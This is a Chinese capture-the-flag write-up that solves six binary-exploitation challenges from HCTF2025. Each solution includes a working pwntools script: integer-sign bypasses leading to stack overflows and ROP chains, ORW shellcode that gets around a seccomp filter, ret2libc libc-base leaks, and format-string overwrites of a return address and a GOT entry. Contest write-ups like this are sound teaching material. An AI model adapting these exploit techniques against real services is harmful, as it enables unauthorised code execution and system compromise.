---
title: HCTF2025 第二/三阶段 PWN 题解
published: 2026-12-16
pinned: false
image: "api"
slug: /hctf2025-pwn-week2
tags: ["Pwn", "CTF"]
category: CTF
draft: false
lang: ""
description: "这是山东大学 HCTF2025 第二、三阶段六道 PWN 方向题目的个人题解，涉及无符号整数绕过、ORW shellcode 绕过 seccomp 沙箱、ret2libc 泄漏 libc 基址，以及格式化字符串漏洞利用与 GOT 表劫持。"
descriptionSource: manual
---

## 题目1：Notebook_Revenge

这道题跟之前Notebook类似，核心代码如下。v5是有符号int，然后判断其是否小于99，最后将v5变成无符号int类型调用`read_text`，表示往v4中写入v5-1个字节。

```c
  _BYTE v4[108]; // [rsp+0h] [rbp-70h] BYREF
  int v5; // [rsp+6Ch] [rbp-4h] BYREF
  v5 = 0;
  if ( (unsigned int)__isoc99_scanf("%u", &v5) == 1 )
  {
    if ( v5 && v5 <= 99 )
    {
      puts("Please enter content:");
      read_text(v4, (unsigned int)v5);
```

栈布局从低到高依次是：v5、v4、saved rbp、return address。除此之外，题目还给了一个`nothing`函数，其调用system函数，以及一个`magic`函数用于将`rbp`的值赋给`rdi`。

所以同样可以使用Notebook中所说的方法，不同的是本题中没有现成的`/bin/sh`，该怎么办呢？注意到`.rodata` 中有字符串：`"game over!!!shellsh"`，其中`sh`位于`0x4020e7`处，所以我们也可以构造`system("sh")`也是一样的效果。rop链构造如下

- 输入-1绕过校验以使得`read_text` 能越界写入，先覆盖掉`v4`和`v5`
- 覆盖`saved rbp`为`0x4020e7`，即字符串`sh`的地址
- 覆盖`return address`为`magic`函数地址
- 覆盖`magic`返回地址为`nothing`函数地址，以执行系统调用

```python
from pwn import *

context.arch = 'amd64'
p = remote('host', port)

sh = 0x4020e7
magic = 0x40127a
nothing = 0x4011d6

payload = b'A' * 0x70 + p64(sh) + p64(magic) + p64(nothing)

p.sendline(b'-1')
p.sendline(payload)

p.interactive()
```

![Notebook_Revenge 拿 shell 截图](https://img.remit.ee/i/bJlE8SW7hUlW)

## 题目2：shellcodeRev

这道题跟之前的`ezShellcode`类似，都是将shellcode写入栈中，然后由于调用了`mprotect`函数使得栈可以被执行。不同之处在于本题开启了沙箱限制`sandbox()`，其核心代码如下：

```c
 v1 = seccomp_init(2147418112);
 seccomp_rule_add(v1, 0, 59, 0);
 seccomp_rule_add(v1, 0, 322, 0);
 seccomp_load(v1);
```

`seccomp_init`创建seccomp 上下文并设置默认动作——`SCMP_ACT_ALLOW`，其中2147418112表示的就是`SCMP_ACT_ALLOW`，也就是说对于没有明确匹配规则的系统调用，默认动作都是允许。而后两个`seccomp_rule_add`对系统调用号为59和322的函数进行禁用，59和322分别是`execve`和`execveat`，这两个系统调用被禁止了而其他所有系统调用都能用。

那我们使用ORW shellcode（**Open-Read-Write**）就好了：先`open`打开`flag`，然后`read`读取`flag`的内容，最后`write`打印出`flag`。

```python
from pwn import *

context.arch = 'amd64'
context.os = 'linux'
p = remote('host', port)
sc = shellcraft.open('flag')
sc += shellcraft.read('rax', 'rsp', 0x100)
sc += shellcraft.write(1, 'rsp', 0x100)
sc += shellcraft.exit(0)
p.sendline(asm(sc))
print(p.recvall(timeout=2).decode(errors='ignore'))
```

![shellcodeRev 获取 flag 截图](https://img.remit.ee/i/4XaZ9LJkhqYR)

## 题目3：leaklibc

ret2libc的题目通常需要这两个条件：

>1.存在溢出，且溢出范围足够大，可以覆盖到返回地址以及更远的区域。
>
>2.存在类似于puts，write这样的函数可以被利用，劫持程序的执行流程后，执行函数打印一些已经执行过的函数的真实地址，以便我们寻找libc的基地址。

本题核心代码如下，其首先给有符号整数`v8`赋值然后判断是否大于32，一眼负数绕过，将`v8`赋值为-1就行了，后面`get_n()`就会超长读取导致栈溢出。

![leaklibc 核心伪代码](https://img.remit.ee/i/HXjWljDqVmwV)

但是程序里没有现成的`system()`函数，也没有类似于`/bin/sh`的字符串，无法直接 `ret2text`，还开启了栈不可执行，无法直接写入shellcode。我们需要到哪里找呢？发现题目附件里还有两个文件：libc库`libc-2.31.so`和动态链接器`ld-2.31.so`，需要使用 libc 中的`system()`和 `/bin/sh`，很自然的想到`ret2libc`。

顺一下思路：libc里有`system()`和 `/bin/sh`，而`system()`和 `/bin/sh`相对于libc的基地址有固定的偏移。但地址随机化导致libc加载地址随机，我们现在只需要找到libc的基地址，就可以执行。那怎么找到基地址呢：找一个libc里已经运行了的函数（比如`puts`），根据动态链接的知识，`puts`在第一次调用后程序的GOT表里会存放有`puts`的绝对地址。而`puts绝对地址 = libc base + puts的偏移`，所以`libc base = puts绝对地址-puts偏移`

在main函数的代码可以看到，main已经调用了`puts`函数，然后告诉我们指向`system()`函数的指针是`v6`，而`/bin/sh`地址是`v5`，`v6(v5)`的意思就是 `system("/bin/sh")`。所以`v4`猜测就是`libc`加载的基地址。

```c
  puts("Now I want to give you an other gift.");
  v4 = 0;
  __isoc99_scanf("0x%lx", &v4);
  puts("This is system_ptr:");
  v6 = (void (__fastcall *)(__int64))(v4 + 336528);
  puts("This is '/bin/sh''s address:");
  v5 = v4 + 1787325;
  puts("If the libc base which you have inputed is right,you can get shell successfully.");
  v6(v5);
```

使用指令查看`puts`函数的偏移量，为`0x84420`:

![查看 libc 中 puts 函数偏移](https://img.remit.ee/i/gYZM9dm1Yrg1)

要获得`puts`的绝对地址，由于GOT表里存放了`puts`的绝对地址，所以只需要构造`puts(puts@got)`；最后绝对地址减去偏移量就是基地址了。

```python
from pwn import *
context.arch = 'amd64'
context.log_level = 'info'
p = remote('host', port)

pop_rdi  = 0x401413
ret      = 0x401104
puts_plt = 0x401080
puts_got = 0x404018
main     = 0x40130f
puts_off = 0x84420

# 阶段 1：负数绕过长度检查，泄漏 puts 地址并回到 main
p.sendlineafter(
    b"How much time do you think you have left to waste?",
    b"-1"
)
p.recvuntil(b"Live your yourself!\n")

payload  = b"A" * 0x38
payload += p64(ret)          # 对齐 puts
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(ret)          # 对齐重新进入的 main
payload += p64(main)
p.sendline(payload)

leak = p.recvline().rstrip(b"\n")
puts_addr = u64(leak.ljust(8, b"\x00"))
libc_base = puts_addr - puts_off
log.success(f"puts = {puts_addr:#x}, libc_base = {libc_base:#x}")

# 阶段 2：返回 main 后会再次进入 vuln，先正常返回
p.sendlineafter(
    b"How much time do you think you have left to waste?",
    b"0"
)
p.recvuntil(b"Live your yourself!\n")
p.sendline(b"A")

# 把 libc base 交给 main 中的 scanf
p.sendlineafter(
    b"Now I want to give you an other gift.\n",
    hex(libc_base).encode()
)
p.interactive()
```

![leaklibc 拿 shell 截图](https://i.imgs.ovh/2026/12/16/ef78919f9beb5113880bd33bde5ba613.png)

## 题目4：HP & The Finale

在`finale`函数中可以看到以下代码，用户输入被`printf`直接打印出来，这时会有格式化字符串漏洞，即用户可以操纵输入来导致栈泄露或地址覆盖。

```c
  fgets(v1, 255, stdin);
  puts("\n");
  printf(v1);
```

继续来看`finale`函数，要想战胜伏地魔，首先要绕过这个if检查，`health`的值加上`attack`的值后，要大于等于`required`才能实现绕过。在`.data`里可以看到初始值 `attack = 100`、`health = 100`、`required = 999999`。这么大的`required`显然不太适合通过`train`函数慢慢增加`attack`的值，因为那需要训练9998 次。

但是我们看到在比较时使用的是无符号数比较，自然想到整数下溢，把`attack`变成负数就好了。使其变为负数的办法只有`horcrux`函数，它能够让`attack`减少。具体的函数逻辑如下，它其实既可以增加也可以减少攻击力，判断方式是生成一个随机数再模2，注意到此时`rand()`函数没有使用种子，所以会使用默认种子`srand(1)`，所以每次启动程序都会生成完全相同的随机序列。

![horcrux 函数核心逻辑](https://img.remit.ee/i/jFxvMiZYg5CY)

glibc 默认序列的前六个值和奇偶性为：

| 次数 | `rand()`   | 奇偶 | 结果     |
| ---- | ---------- | ---- | -------- |
| 1    | 1804289383 | 奇   | 遭到伏击 |
| 2    | 846930886  | 偶   | 找到魂器 |
| 3    | 1681692777 | 奇   | 遭到伏击 |
| 4    | 1714636915 | 奇   | 遭到伏击 |
| 5    | 1957747793 | 奇   | 遭到伏击 |
| 6    | 424238335  | 奇   | 遭到伏击 |

因此连续选 6 次 `horcrux` 后，他们的和变为-30，可以绕过检查了。

```text
attack = 100 - 5×10 + 1×20 = 70
health = 100 - 5×40 = -100
attack + health = -30
```

进入 `finale()` 后，由程序自身给出的提示可知发送`%46$p`就可以泄露`main`函数的基地址，而这个基地址减去 `0x48`，就是 `finale()` 返回地址在栈上的位置。最后将返回地址修改为`backdoor`地址即可。

> [!NOTE]
> 根据 x86-64 System V 的函数调用约定，`printf` 的格式化参数位置规则为：第一个参数固定是格式字符串，位于 `RDI`，`%1$`～`%5$` 分别对应寄存器中的 `RSI`、`RDX`、`RCX`、`R8`、`R9`；`%6$` 对应调用时的 `RSP`，之后每增加一个编号，地址增加 8 字节，第 `k` 个参数（`k≥6`）存放的位置是 `RSP + 8*(k-6)`。

```python
#!/usr/bin/env python3
from pwn import *
context.arch = 'amd64'
p = remote('host', port)

# 绕过 finale 判断
for _ in range(6):
    p.sendlineafter(b"Your choice: ", b"2")

# 第一次进入 finale，泄漏 main_rbp
p.sendlineafter(b"Your choice: ", b"3")
p.recvuntil(b"Speak your spell, wizard:")
p.sendline(b"%46$p")
main_rbp = int(p.recvuntil(b"Voldemort snarled", drop=True).strip(), 16)
return_addr = main_rbp - 0x48

# 将 finale 返回地址改为backdoor
fmt = b"%1$5807c%9$hn"  
payload = fmt + b"\x00"
payload += b"A" * (24 - len(payload))
payload += p64(return_addr)

p.sendlineafter(b"Your choice: ", b"3")
p.recvuntil(b"Speak your spell, wizard:")
p.sendline(payload)

p.recvuntil(b"And then - slowly, he fell.")
p.interactive()
```

![HP & The Finale 拿 shell 截图](https://img.remit.ee/i/hmJwpzCCEFoe)

## 题目5：HP & The Finale [REVENGED]

首先需要满足`health + attack >= required`，`required`是一个无符号数，其初始值为`999999`。所以还是下溢出的构造，调用`horcrux()`使得 `attack + health < 0`即可。

反汇编一下看到了finale函数有格式化字符串漏洞，且文件也给有一个backdoor函数，很容易想到通过格式化字符串漏洞修改返回地址为backdoor函数的地址。但是这道题跟之前不同的是：无论进入哪个分支都会执行`exit(0)`退出程序，压根不会返回，所以修改返回地址没用。

```c
    fgets(s, 255, stdin);
    puts("\n");
    printf(s);
```

既然改不了返回地址，但是最终还是要调用`exit(0)`，要调用`exit(0)`就必须要查GOT表（因为它没在本模块定义需要动态链接），那我们把GOT表中关于`exit()`表项的地址改为`backdoor`不就行了。

在动态链接中，调用外部函数 `exit()` 时会遇到`call exit@plt`，进入PLT桩代码，最后再通过 GOT 跳转到真正的 `exit`。`backdoor` 地址固定为 `0x40170c`，从下面这图可以看到存放exit地址的GOT表项的地址为`0x404050`。所以只需要将`0x404050`改成`0x40170c`。

![查看 exit 的 GOT 表地址](https://i.imgs.ovh/2026/12/16/5d70755b102502dfc107121b3d965873.png)

```python
from pwn import *
context.arch = 'amd64'
p = remote('host', port)

for _ in range(6):
    p.sendlineafter(b"Your choice: ", b"2")

# 进入 finale
p.sendlineafter(b"Your choice: \n", b"3")
p.recvuntil(b"Speak your spell, wizard:\n")
payload = b"%6$5900c%14$hn".ljust(0x40, b"A") + p64(0x404050)
p.sendline(payload)
p.recvuntil(b"And then - slowly, he fell.\n")
p.interactive()
```

![HP & The Finale REVENGED 拿 shell 截图](https://i.imgs.ovh/2026/12/16/9dac24156920e115be09718d894c7b76.png)

## 题目6：leaklibc_revenge

题目没有`system()`也没有`/bin/sh`，依旧是ret2libc。反编译可以看到，`v5`可以赋值为-1从而绕过判断，然后进入`get_n`函数，表示缓冲区的大小，而函数传入的参数是`unsigned int`类型，所以可以写入到栈上任意大的位置中。

跟上题类似，还是使用调用 `puts(puts@got)` 泄漏 libc 基地址，但是我们并不知道`puts`、`system()`、`/bin/sh`三个在libc中的偏移量。可以使用以下指令查看，得知三个的偏移量分别为`0x84420`、`0x52290`、`0x1b45bd`。

```bash
readelf -Ws libc-2.31.so | grep -E ' puts@@| system@@'
strings -a -t x libc-2.31.so | grep '/bin/sh'
```

![查看 libc 中 puts、system 与 /bin/sh 偏移](https://i.imgs.ovh/2026/12/16/40f2c360d193ff2610e278229baaa8a3.png)

思路还是：根据格式化字符串漏洞，打印出GOT表中存放的`puts`函数绝对地址，然后根据上述计算出的偏移量，得出当前libc在内存中的基地址。使用这个基地址就能获得`system()`和`/bin/sh`的绝对地址。然后返回`main`函数，再次进入`vuln`函数并溢出，修改`vuln`的返回地址为`system()`的地址，将`/bin/sh`放入`RDI`，最后执行函数。

```python
from pwn import *
context.arch = 'amd64'
p = remote('host', port)

ret      = 0x401394
pop_rdi  = 0x401383
puts_plt = 0x401070
puts_got = 0x404018
main     = 0x4012ef

puts_off   = 0x84420
system_off = 0x52290
binsh_off  = 0x1b45bd

prompt = b"How much time do you think you have left to waste?\n"
banner = b"Years may wrinkle the skin,but to give up enthusiasm wrinkles the soul.\n"

# 第一次溢出：泄漏 puts@got，然后返回 main
p.sendlineafter(prompt, b"-1")
p.recvuntil(b"Live your yourself!\n")

payload1  = b"A" * 0x38
payload1 += p64(ret)          # 对齐 puts
payload1 += p64(pop_rdi)
payload1 += p64(puts_got)
payload1 += p64(puts_plt)
payload1 += p64(ret)          # 对齐重新进入的 main
payload1 += p64(main)
p.sendline(payload1)

# 读取 puts(puts_got) 的输出
data = p.recvuntil(banner)
leak = data[:-len(banner) - 1]        
puts_addr = u64(leak.ljust(8, b"\x00"))

libc_base = puts_addr - puts_off
system = libc_base + system_off
binsh  = libc_base + binsh_off

log.success(f"puts = {puts_addr:#x}")
log.success(f"libc_base = {libc_base:#x}")

# 第二次溢出：调用 system("/bin/sh")
p.sendlineafter(prompt, b"-1")
p.recvuntil(b"Live your yourself!\n")

payload2  = b"A" * 0x38
payload2 += p64(ret)          # 对齐 system
payload2 += p64(pop_rdi)
payload2 += p64(binsh)
payload2 += p64(system)
p.sendline(payload2)
p.interactive()
```

![leaklibc_revenge 拿 shell 截图](https://i.imgs.ovh/2026/12/16/ad7c2498d0a922ac804c03ce95e58fdc.png)
